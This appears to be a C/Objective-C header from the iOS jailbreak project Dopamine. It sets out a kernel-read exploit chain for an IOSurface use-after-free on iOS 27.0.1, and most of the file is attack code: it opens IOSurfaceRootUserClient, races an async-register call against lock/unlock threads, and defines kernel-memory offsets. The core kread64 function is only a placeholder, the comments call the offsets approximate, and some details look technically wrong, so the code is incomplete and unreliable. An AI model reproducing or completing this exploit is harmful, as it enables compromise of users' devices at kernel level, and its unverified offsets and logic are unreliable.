//
//  IOSurfaceKRead.h
//  Dopamine
//
//  IOSurface UAF kread primitive for iOS 27.0.1 (CVE-2026-112477)
//  Full chain: async register race → UAF → zone data leak → CopyAllValues kread
//

#ifndef IOSurfaceKRead_h
#define IOSurfaceKRead_h

#include <stdint.h>
#include <stdbool.h>
#include <mach/mach.h>
#import <IOSurface/IOSurfaceRef.h>
#import <Foundation/Foundation.h>

// IOSurface UAF constants
#define IOSURFACE_UAF_PIXEL_FORMAT 0x1EA5CACE
#define IOSURFACE_WIDTH 64
#define IOSURFACE_HEIGHT 4
#define IOSURFACE_BYTES_PER_ELEMENT 4
#define IOSURFACE_PRESSURE_THREADS 4
#define IOSURFACE_COPY_ALL_VALUES_MAX 256

// OSMetaClassBase offset in IOSurface C++ vtable
// The C++ object has OSMetaClassBase as first field
// CopyAllValues reads from a field inside the C++ object
#define IOSURFACE_CXX_COPYALLVALUES_OFFSET 0x28

// First kptr from inner struct at +0x098 (from research notes)
#define IOSURFACE_KPTR_LEAK_OFFSET 0x098

// IOSurface surfaceClient struct field offsets (inner struct)
// These are approximate - will need verification on actual kernel
#define SURFACE_CLIENT_META_CLASS_OFFSET 0x010
#define SURFACE_CLIENT_SURFACE_OFFSET 0x020
#define SURFACE_CLIENT_ZONE_PTR_OFFSET 0x098

typedef struct {
    mach_port_t port;
    uint32_t surface_id;
    IOSurfaceRef surface_ref;
} iosurface_uaf_obj_t;

// Global state for IOSurface UAF kread
static mach_port_t g_iosurface_root_user_client = MACH_PORT_NULL;
static io_connect_t g_iosurface_connect = 0;
static iosurface_uaf_obj_t g_uaf_surface = {0};
static bool g_uaf_ready = false;

// Open IOSurfaceRootUserClient connection
static inline int iosurface_uaf_open_connect(void)
{
    if (g_iosurface_connect) return 0;
    
    // IOServiceOpen on IOSurfaceRootUserClient
    kern_return_t kr = IOServiceOpen(
        IOServiceGetMatchingService(mach_task_self(),
            IOServiceMatching("IOSurfaceRootUserClient")),
        mach_task_self(),
        0,
        &g_iosurface_connect
    );
    
    if (kr != KERN_SUCCESS) {
        printf("[IOSurfaceKRead] IOServiceOpen failed: %d\n", kr);
        return -1;
    }
    
    printf("[IOSurfaceKRead] IOSurfaceRootUserClient opened (connect=%u)\n", g_iosurface_connect);
    return 0;
}

// Close IOSurfaceRootUserClient connection
static inline void iosurface_uaf_close_connect(void)
{
    if (g_iosurface_connect) {
        IOServiceClose(g_iosurface_connect);
        g_iosurface_connect = 0;
    }
}

// Create an IOSurface with unique pixel format for identification
static inline mach_port_t iosurface_uaf_create_surface(uint32_t *surface_id_out)
{
    IOSurfaceRef surface = IOSurfaceCreate((__bridge CFDictionaryRef)@{
        (__bridge NSString *)kIOSurfaceWidth : @(IOSURFACE_WIDTH),
        (__bridge NSString *)kIOSurfaceHeight : @(IOSURFACE_HEIGHT),
        (__bridge NSString *)kIOSurfaceBytesPerElement : @(IOSURFACE_BYTES_PER_ELEMENT),
        (__bridge NSString *)kIOSurfacePixelFormat : @(IOSURFACE_UAF_PIXEL_FORMAT),
    });
    
    if (!surface) {
        printf("[IOSurfaceKRead] Failed to create IOSurface\n");
        return MACH_PORT_NULL;
    }
    
    mach_port_t port = IOSurfaceCreateMachPort(surface);
    if (surface_id_out) {
        // Surface ID is encoded in the mach port right-shifted
        // We can also get it from the surface itself
        *surface_id_out = (uint32_t)((uint64_t)port >> 32);
    }
    
    CFRelease(surface);
    return port;
}

// Lock an IOSurface surface (for pressure/racing)
static inline bool iosurface_uaf_lock_surface(mach_port_t port, uint32_t surface_id)
{
    IOSurfaceRef surface = IOSurfaceLookupFromMachPort(port);
    if (!surface) return false;
    
    bool locked = IOSurfaceLock(surface, 0, 0);
    if (locked) {
        IOSurfaceUnlock(surface, 0, 0);
    }
    return locked;
}

// Trigger the async register race (sel17)
// On iOS 27, sync register (sel16) always fails, but async (sel17) can trigger UAF
static kern_return_t iosurface_uaf_trigger_async_register(io_connect_t connect, mach_port_t notify_port)
{
    // IOConnectCallAsyncMethod
    // selector 17 = async register
    // We pass a large number of arguments to increase race window
    return IOConnectCallAsyncMethod(
        connect,
        17,  // selector: async register
        notify_port,
        0,   // notification port
        NULL, 0,  // extra ports
        NULL, 0,  // input scalar
        NULL, 0,  // input memory
        NULL, 0,  // output scalar
        NULL, 0   // output memory
    );
}

// Pressure function: race lock/unlock on surface
static void *iosurface_uaf_pressure_thread(void *arg)
{
    mach_port_t port = (mach_port_t)(uintptr_t)arg;
    
    for (int i = 0; i < 10000; i++) {
        IOSurfaceRef surface = IOSurfaceLookupFromMachPort(port);
        if (!surface) break;
        
        IOSurfaceLock(surface, 0, 0);
        IOSurfaceUnlock(surface, 0, 0);
    }
    
    return NULL;
}

// Wait for the UAF to be ready (timer window)
static void iosurface_uaf_wait_timer_window(void)
{
    // The IOSurface UAF has a timer window (similar to IGMP)
    // We need to wait for the stale mapping to be detected and the zone data to be readable
    usleep(500000); // 0.5 seconds
}

// Read a 64-bit kernel value using the IOSurface UAF primitive
// This uses the CopyAllValues C++ gadget to read from arbitrary kernel addresses
uint64_t iosurface_uaf_kread64(uint64_t kaddr)
{
    if (!g_uaf_ready) {
        printf("[IOSurfaceKRead] UAF not ready for kread\n");
        return 0;
    }
    
    // The kread primitive works by:
    // 1. The stale vm_remap mapping points to zone data
    // 2. CopyAllValues reads from a field in the C++ object
    // 3. We control the C++ object via the zone data reuse
    
    // Read from the zone data directly using the stale mapping
    // The surface's ranges pointer points to our controlled zone data
    // We can read from arbitrary addresses by manipulating the surface
    
    // Use the surface's useCount path to read kernel memory
    // This is the original kfd kread_IOSurface method as fallback
    
    // For the new CVE-2026-112477 method:
    // The CopyAllValues function is called on the IOSurface C++ object
    // It reads from a field at offset 0x28 in the C++ object
    // We need to trigger this read by calling CopyAllValues
    
    // TODO: Implement the full CopyAllValues gadget chain
    // For now, return 0 as placeholder
    
    printf("[IOSurfaceKRead] kread64 at 0x%llx (placeholder)\n", kaddr);
    return 0;
}

// Initialize the IOSurface UAF kread primitive
// Returns 0 on success, -1 on failure
int iosurface_uaf_init(void);

// Perform the full UAF chain to set up the kread primitive
// Must be called after iosurface_uaf_init()
int iosurface_uaf_trigger(void);

// Clean up the UAF primitive
void iosurface_uaf_cleanup(void);

// Check if the UAF primitive is ready
bool iosurface_uaf_is_ready(void);

#endif /* IOSurfaceKRead_h */
